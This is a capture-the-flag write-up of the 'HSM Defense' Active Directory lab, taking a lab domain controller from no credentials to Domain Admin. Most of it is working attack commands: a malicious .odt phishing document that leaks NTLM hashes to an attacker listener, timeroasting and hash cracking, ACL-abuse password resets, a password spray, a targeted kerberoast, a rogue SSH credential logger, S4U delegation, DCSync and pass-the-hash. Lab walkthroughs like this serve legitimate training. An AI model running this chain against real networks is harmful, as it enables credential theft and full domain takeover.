# Hack Smarter: HSM Defense (Hard) Writeup

**Platform:** Hack Smarter | **Difficulty:** Hard | **Type:** Active Directory | **Completed:** 30 Dec 2026 | **Verified completion:** https://www.hacksmarter.org/completion/396cdee5c9fe5eff

HSM Defense is a single Domain Controller box and I did this one fully blackbox, no handed creds. The lab gives you kelly.johnson up front but it also mentions there's a no-cred path if you want the challenge, so I went that way. The foothold turns out to be a careers site that asks for job applications as `.odt` files and an inbox that opens them, which leaks an employee's NTLM hash over SMB. After that it's a long BloodHound driven ACL chain: timeroasting a static machine-account password, a WriteOwner into a help desk group, a logonHours unlock, a MariaDB default-password spray to the user flag, an OU move to set up a targeted kerberoast, an SSH credential logger to steal a machine account, and finally constrained delegation on that machine account to S4U as the Domain Admin and DCSync.

One thing shapes this whole box: **NTLM is turned off across the domain**. Every tool has to be pushed into Kerberos, and that single fact is what caused me most of my grief. I left those mistakes in below instead of cleaning them up.

The box was at `10.1.157.209` and my tun0 was `10.200.153.212`. Swap both for yours.

## Target

**DC.hsm-defense.local** (`hsm-defense.local`), Windows Server 2019. One host runs everything: IIS on 80, an hMailServer (SMTP 25, POP3 110, IMAP 143, submission 587), DNS on 53, NTP on UDP 123, and the full AD stack (Kerberos, LDAP/LDAPS, SMB, WinRM, RDP).

## 1. Recon

Full TCP sweep first.

```
nmap -p- --min-rate 2000 -Pn 10.1.157.209 -oN allports.txt
```

![nmap full port scan](images/01-recon-nmap.png)

Normal DC spread, but three things stand out on top of it: IIS on 80 (an "Office Careers" page when I browsed it), an hMailServer across the mail ports, and WinRM. A careers site plus a live mail server is a phishing setup, so I kept that in mind.

DNS is open on 53 so I poked at it. dnsrecon gave me nothing on reverse, but nslookup confirmed the domain and the DC name.

```
dnsrecon -r 10.1.157.0/24 -n 10.1.157.209 -d hsm-defense.local
nslookup -type=any hsm-defense.local 10.1.157.209
```

![dns enumeration](images/02-recon-dns.png)

## 2. Timeroasting (unauthenticated)

NTP is open on 123, so the first free swing with no creds is timeroasting. MS-SNTP hands back a password-derived hash for any machine account by RID without authenticating, so I ran NetExec's module with a null session.

```
nxc smb 10.1.157.209 -u '' -p '' -M timeroast
```

![timeroast machine account hashes](images/03-timeroast.png)

Two things here. The `(NTLM:False)` on that line is the tell for the whole box, NTLM is off. And I got three SNTP hashes back for RIDs 1000, 1105 and 1122. Cracked them offline with hashcat.

```
hashcat -m 31300 --username hash.hash /usr/share/wordlists/rockyou.txt
```

![hashcat cracks RID 1105](images/04-timeroast-crack.png)

**RID 1105 cracked to `Password123`.** RID 1000 is the DC (random password, never cracks) and 1122 held. Here was my first wall: I had a password but only a **RID**, no account name. Anonymous LDAP and DNS are both locked down here, so I couldn't turn 1105 into a name yet.

```
ldapsearch -x -H ldap://10.1.157.209 -b "DC=hsm-defense,DC=local" "(objectClass=computer)" sAMAccountName objectSid
```

![anonymous ldap denied](images/05-anon-ldap-fail.png)

`In order to perform this operation a successful bind must be completed.` So I parked the password and moved on. A cracked RID with no name isn't useless, I just needed a real account first to put a name to it, which happens later.

## 3. Web enumeration

Back to IIS. The careers page tells applicants to send their CV as a LibreOffice `.odt` to `careers@hsm-defense.local`.

![careers apply via email](images/06-web-careers.png)

A vhost fuzz turned up a support portal sitting behind basic auth.

```
curl -I -H "Host: support.hsm-defense.local" http://10.1.157.209
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.hsm-defense.local" -u http://hsm-defense.local -ac
```

![support portal 401](images/07-web-support-401.png)

![ffuf finds support](images/08-web-ffuf.png)

A site that insists on `.odt` specifically is worth a closer look. The known trick for this is **CVE-2018-10583**, an external SMB reference embedded in the document that fires the second it's opened and leaks the opener's NetNTLM.

## 4. Initial access, phishing the careers inbox

Found the Metasploit module by just searching for it, then read the module info to make sure it was a NetNTLM leak generator and not something else.

```
msfconsole -q
search odt
info auxiliary/fileformat/odt_badodt
```

![msf search odt](images/09-odt-search.png)

![odt_badodt module info](images/10-odt-info.png)

Built the malicious doc pointing at my listener.

```
use auxiliary/fileformat/odt_badodt
set LHOST 10.200.153.212
set FILENAME cv.odt
run
```

![generate malicious odt](images/11-odt-generate.png)

odt_badodt wants to run as root, it reads its template files from a root-owned folder, so `sudo msfconsole`. With `cv.odt` built I started Responder and emailed it to the careers address with swaks. The mail server takes anonymous mail.

```
sudo responder -I tun0
swaks --server DC.hsm-defense.local --to 'careers@hsm-defense.local' --from 'chrissucks@pagpag.com' --header 'Subject: application' --body 'cv below' --attach @cv.odt
```

![swaks delivers the odt](images/12-phish-swaks.png)

A moment later the applicant opened it and Responder caught a **NetNTLMv2 for HSMDEFENSE\kelly.johnson**.

![responder catches kelly](images/13-phish-responder.png)

Cracked it with John.

```
john --wordlist=/usr/share/wordlists/rockyou.txt kelly.hash
```

![john cracks kelly](images/14-phish-crack.png)

**kelly.johnson : `Lordofwar`.** Foothold, and this time it's a named user, so I'm past the RID problem from Phase 2. This also matches the assumed-breach creds the lab hands out, so the blackbox path and the easy path land on the same user.

![assumed breach note](images/15-assumed-breach-note.png)

## 5. Enumeration as kelly.johnson

Validated over Kerberos (`-k`, since NTLM is dead) and ran BloodHound.

```
nxc smb DC.hsm-defense.local -u kelly.johnson -p 'Lordofwar' -k
bloodhound-python -c All -d hsm-defense.local -u kelly.johnson -p 'Lordofwar' -k -ns 10.1.157.209 -dc DC.hsm-defense.local --zip
```

![validate kelly over kerberos](images/16-validate-kelly.png)

![bloodhound collection](images/17-bloodhound-collect.png)

The collection resolved the computer accounts, and there it is: **RID 1105 is HELPDESK01$**, the exact account I cracked blind off NTP. I never needed anonymous LDAP, I needed any authenticated collection, and the phish gave me that.

## 6. HELPDESK01$ into the servicedesk group

BloodHound shows **HELPDESK01$ has WriteOwner on the `servicedesk` group**.

![helpdesk01 writeowner servicedesk](images/18-bh-helpdesk-writeowner.png)

WriteOwner on a group is the standard three-step: take ownership, grant yourself full control, add yourself in. First a TGT for the machine account.

```
impacket-getTGT 'hsm-defense.local/HELPDESK01$:Password123' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/HELPDESK01\$.ccache
```

![helpdesk01 tgt](images/19-helpdesk-tgt.png)

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' set owner 'servicedesk' 'HELPDESK01$'
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' add genericAll 'servicedesk' 'HELPDESK01$'
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' add groupMember 'servicedesk' 'HELPDESK01$'
```

![servicedesk takeover](images/20-servicedesk-takeover.png)

The point of joining the group is that the group is what holds the next right. **servicedesk has ForceChangePassword over luke.harrison, ethan.mercer and jason.caldwell.**

![servicedesk forcechangepassword](images/21-bh-servicedesk-fcp.png)

This is where I lost some time. My first reset died with `insufficientAccessRights`.

![reset fails on stale ticket](images/22-reset-luke-stale-fail.png)

The TGT I was using got minted **before** I joined servicedesk, so it didn't carry the new group SID. Re-request the ticket, re-export, then it works. New permission means a new ticket, every single time, and this caught me out over and over on this box.

```
impacket-getTGT 'hsm-defense.local/HELPDESK01$:Password123' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/HELPDESK01\$.ccache
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' set password luke.harrison 'Chrispagpag123!'
```

![reset luke after refreshing ticket](images/23-reset-luke.png)

## 7. Unlocking jason.caldwell (logonHours)

jason is the account I actually want (he's in Remote Management Users) but he's locked out. As luke I dumped the per-attribute write rights.

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'luke.harrison' get writable --detail
```

![luke can write jason logonHours](images/24-luke-writable-logonhours.png)

**luke has WRITE on jason.caldwell's logonHours.** That attribute is a 21-byte bitmask, one bit per hour of the week, and jason's was all zeros, which blocks logon every hour. I wanted it cleared.

I tried reading and writing it with `ldapsearch -Y GSSAPI` first and fell into a hole: `No worthy mechs found` (the GSSAPI SASL plugin wasn't installed, fixed with `apt install libsasl2-modules-gssapi-mit`), then `Cannot contact any KDC` because my krb5.conf had no usable KDC entry. I gave up on SASL and did it with bloodyAD instead, which just uses the ccache. Clearing the attribute drops the restriction completely.

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'luke.harrison' set object jason.caldwell logonHours
```

![clear logonHours](images/25-clear-logonhours.png)

Then reset jason through servicedesk (refresh the HELPDESK01$ ticket first). I lost a couple more minutes because KRB5CCNAME was still pointing at a different user's ccache, which throws the same "Password can't be changed" error. The account you're actually authenticated as matters, not the `-u` label.

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local -u 'HELPDESK01$' set password jason.caldwell 'Chrispagpag123!'
```

![reset jason](images/26-reset-jason.png)

jason is in Remote Management Users, so he gets me a shell.

![jason member of remote management users](images/27-bh-jason-rmu.png)

## 8. jason.caldwell and the MariaDB loot

WinRM in over Kerberos and look for local listeners. (Two things that bit me here: spell the ccache file right, `jason.caldwell` not `jason.cladwell`, and fix krb5.conf so evil-winrm's Ruby GSSAPI can find the KDC. It has no `-dc-ip` escape hatch like impacket does.)

```
impacket-getTGT 'hsm-defense.local/jason.caldwell:Chrispagpag123!' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/jason.caldwell.ccache
evil-winrm -i DC.hsm-defense.local -r hsm-defense.local
netstat -ano | findstr LISTENING
```

![jason netstat](images/28-jason-netstat.png)

**MariaDB is listening on 127.0.0.1:3306**, local only, which usually means creds sitting on disk. Read the config.

```
type "C:\Program Files\MariaDB 10.6\data\my.ini"
```

![mariadb my.ini](images/29-mariadb-myini.png)

The `[internal_app]` block leaks `database_password=pa$$w0rd12`. Queried the employees table.

```
& "C:\Program Files\MariaDB 10.6\bin\mysql.exe" -h 127.0.0.1 --protocol=tcp -u root -p'pa$$w0rd12' -D new_employees -e "SELECT * FROM employees;"
```

![dump new_employees](images/30-db-dump.png)

Three MD5 hashes, and **two of them are identical** (aaron.pierce and nathan.reed). A shared hash in a table called `new_employees` points straight at a default password, so I cracked the duplicate.

```
hashcat -a0 -m0 w.hash /usr/share/wordlists/rockyou.txt
```

![crack the duplicate md5](images/31-md5-crack.png)

**Default password: `//newpassword123`.**

## 9. Password spray to the user flag

Sprayed it across the domain.

```
nxc smb DC.hsm-defense.local -u users.txt -p '//newpassword123' -k --continue-on-success
```

![spray hits](images/32-spray.png)

Hits on aaron.pierce and caleb.turner. caleb is the one I want, he's an IT OU Operator and he's in Remote Management Users, so WinRM in.

```
impacket-getTGT 'hsm-defense.local/caleb.turner://newpassword123' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/caleb.turner.ccache
evil-winrm -i DC.hsm-defense.local -r hsm-defense.local
```

![caleb shell](images/33-caleb-shell.png)

```
type C:\Users\caleb.turner\Desktop\user.txt
```

**User flag: `FLAG[<user_flag>]`.**

![user flag](images/34-user-flag.png)

## 10. OU move to take over oscar.mazerath

This part is sneaky. caleb is in **IT OU Operators**, which has GenericAll with inheritance on the IT-Tier2, Tier3 and Tier4 OUs, but **not** Tier1.

![caleb in IT OU Operators](images/35-bh-caleb-ouops.png)

oscar.mazerath lives in IT-Tier1 where I have no control over him. So move him into a tier I do control. I rewrote his DN from Tier1 to Tier3.

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'caleb.turner' set object 'CN=oscar.mazerath,OU=IT-Tier1,DC=hsm-defense,DC=local' distinguishedName -v 'CN=oscar.mazerath,OU=IT-Tier3,DC=hsm-defense,DC=local'
```

![move oscar to tier3](images/36-oumove.png)

I had to add `--dns 10.1.157.209` to bloodyAD from here on. This newer build on Python 3.14 wouldn't resolve the DC for Kerberos otherwise and kept throwing "dc must be a resolvable hostname if no dns provided". With oscar inside Tier3 I inherit full control over him, so I reset him.

```
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'caleb.turner' set password oscar.mazerath 'Chrispagpag123!'
```

![reset oscar](images/37-reset-oscar.png)

## 11. Targeted kerberoast on ryan.cole

oscar is in IT-SUPPORT, which has **GenericWrite over ryan.cole** (and a couple of others).

![oscar genericwrite ryan](images/38-bh-oscar-genwrite.png)

Grabbed oscar's ticket, downgraded ryan to RC4 and planted a fake SPN so the KDC would hand me a crackable ticket.

```
impacket-getTGT 'hsm-defense.local/oscar.mazerath:Chrispagpag123!' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/oscar.mazerath.ccache
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'oscar.mazerath' set object ryan.cole msDS-SupportedEncryptionTypes -v 4
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'oscar.mazerath' set object ryan.cole servicePrincipalName -v 'HTTP/planted.hsm-defense.local'
```

![oscar tgt](images/39-oscar-tgt.png)

![downgrade ryan to rc4 and plant spn](images/40-ryan-rc4-spn.png)

Then roasted him. The `-dc-host` flag is required here, without it GetUserSPNs tries NTLM and dies.

```
impacket-GetUserSPNs 'hsm-defense.local/oscar.mazerath' -k -no-pass -dc-host DC.hsm-defense.local -request-user ryan.cole -outputfile ryan.hash
```

![roast ryan](images/41-roast-ryan.png)

```
hashcat -m 13100 ryan.hash /usr/share/wordlists/rockyou.txt
```

![crack ryan](images/42-crack-ryan.png)

**ryan.cole : `napalmcrack`.** Forcing RC4 is what makes this a fast `-m 13100` crack instead of an AES ticket I'd never break.

## 12. SSH credential interception

ryan is in Remote Desktop Users but has no useful BloodHound edges, so the loot is on his desktop, not in the graph. RDP in over Kerberos.

```
impacket-getTGT 'hsm-defense.local/ryan.cole:napalmcrack' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/ryan.cole.ccache
xfreerdp3 /v:DC.hsm-defense.local /u:ryan.cole /d:hsm-defense.local /dynamic-resolution +clipboard /cert:ignore
```

(Watch the password here. I wasted a round passing oscar's reset value by mistake, and RDP NLA falls back to the blocked NTLM when the Kerberos preauth fails, which shows up as `ERRCONNECT_NTLM_BLOCKED`.)

On the desktop there's a custom tool, **HSM_Terminal** ("Secure Remote Access Terminal"), plus an email and an IT ticket.

![rdp desktop](images/43-rdp-desktop.png)

The email lays the whole bug out for me: the SSH remote tool talks to legacy factory terminals with little or no encryption and is supposed to stay internal only.

![ssh tool email](images/44-ticket-email.png)

So this is a rogue-server play: point the tool at my box and log whatever it sends. Responder doesn't do SSH, so I used a honeypot SSH server (westenfelder's SSHLog). Two snags: I first cloned the wrong "sshlog" (an eBPF session monitor, the one with cmake and libsshlog, which is not a credential catcher), and the right one won't build until you `apt install libcrypt-dev` for a missing `crypt.h`. It also wants port 22, so stop the local sshd.

```
git clone https://github.com/westenfelder/SSHLog && cd SSHLog
sudo apt install -y libcrypt-dev
go build -o sshlog SSHLog.go
sudo systemctl stop ssh
sudo ./sshlog
```

In HSM_Terminal I set the target host to my Kali IP and port 22 and hit connect.

![hsm terminal pointed at kali](images/45-hsm-terminal.png)

![sshlog captures itops01](images/46-sshlog-capture.png)

**ITOPS01$ : `paSSword2459`.**

## 13. Constrained delegation

Two more edges close the loop. **ITOPS01$ has WriteDACL over svc_delegate.**

![itops writedacl svc_delegate](images/47-bh-itops-writedacl.png)

Take svc_delegate: grant full control, then reset it.

```
impacket-getTGT 'hsm-defense.local/ITOPS01$:paSSword2459' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/ITOPS01\$.ccache
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'ITOPS01$' add genericAll svc_delegate 'ITOPS01$'
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'ITOPS01$' set password svc_delegate 'Chrispagpag123!'
```

![itops tgt](images/48-itops-tgt.png)

![svc_delegate takeover](images/49-svcdelegate-takeover.png)

And **svc_delegate has GenericWrite over HELPDESK01$**, which loops right back to the first account I cracked.

![svc_delegate genericwrite helpdesk01](images/50-bh-svcdelegate-genwrite.png)

As svc_delegate I set up HELPDESK01$ for protocol transition and pointed its delegation at the DC's **ldap** service (ldap is in the DC's SPN list and is enough for DCSync).

```
impacket-getTGT 'hsm-defense.local/svc_delegate:Chrispagpag123!' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/svc_delegate.ccache
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'svc_delegate' add uac 'HELPDESK01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
bloodyAD -k --host DC.hsm-defense.local -d hsm-defense.local --dns 10.1.157.209 -u 'svc_delegate' set object 'HELPDESK01$' msDS-AllowedToDelegateTo -v 'ldap/DC.hsm-defense.local'
```

![svc_delegate tgt](images/51-svcdelegate-tgt.png)

![configure constrained delegation](images/52-config-delegation.png)

## 14. S4U, DCSync, root

Using HELPDESK01$, S4U2Self and S4U2Proxy to mint an LDAP ticket as Administrator.

```
impacket-getTGT 'hsm-defense.local/HELPDESK01$:Password123' -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/HELPDESK01\$.ccache
impacket-getST -k -no-pass -spn 'ldap/DC.hsm-defense.local' -impersonate Administrator -dc-ip 10.1.157.209 'hsm-defense.local/HELPDESK01$'
```

![helpdesk tgt for s4u](images/53-helpdesk-tgt-s4u.png)

![s4u impersonate administrator](images/54-s4u.png)

Point KRB5CCNAME at the Administrator ccache and DCSync.

```
export KRB5CCNAME=$(pwd)/Administrator@ldap_DC.hsm-defense.local@HSM-DEFENSE.LOCAL.ccache
impacket-secretsdump -k -no-pass -just-dc-user Administrator DC.hsm-defense.local
```

![dcsync administrator](images/55-dcsync.png)

That drops the **Administrator NT hash `639428eb318f47dae9703363da3fb30f`**. Pass it for a TGT and WinRM in.

```
impacket-getTGT 'hsm-defense.local/Administrator' -hashes :639428eb318f47dae9703363da3fb30f -dc-ip 10.1.157.209
export KRB5CCNAME=$(pwd)/Administrator.ccache
evil-winrm -i DC.hsm-defense.local -r hsm-defense.local
```

![administrator tgt](images/56-admin-tgt.png)

```
type C:\Users\Administrator\Desktop\root.txt
```

**Root flag: `FLAG[<root_flag>]`. Domain Admin.**

![root flag](images/57-root-flag.png)

## Flags

```
User: FLAG[<user_flag>]
Root: FLAG[<root_flag>]
```

## Summary

Blackbox foothold was a careers inbox that opened a crafted `.odt` (CVE-2018-10583) and leaked kelly.johnson's NetNTLMv2 over SMB, which cracked to a real login. Alongside that I timeroasted a static machine password off NTP and cracked HELPDESK01$ blind, but couldn't name the RID until BloodHound tied it back once I had kelly. From there it was a pure ACL chain: HELPDESK01$ WriteOwner into servicedesk, ForceChangePassword to reset luke and jason, a logonHours unlock to bring jason back, a MariaDB default password left on disk, a spray to caleb.turner for the user flag, an OU move to take over oscar, a targeted kerberoast of ryan.cole, an SSH logger to grab ITOPS01$, and finally constrained delegation on HELPDESK01$ to S4U as Administrator and DCSync.

With NTLM off the whole box runs on Kerberos, so the stuff that actually slowed me down was never the attacks, it was the plumbing: regenerating the TGT after every group or ACL change so the new SID lands in the ticket, pointing KRB5CCNAME at the right account, getting a working krb5.conf so the GSSAPI tools could find the KDC, and remembering `-dc-host` on GetUserSPNs. Sort the Kerberos side out and the rest of the chain is straightforward.
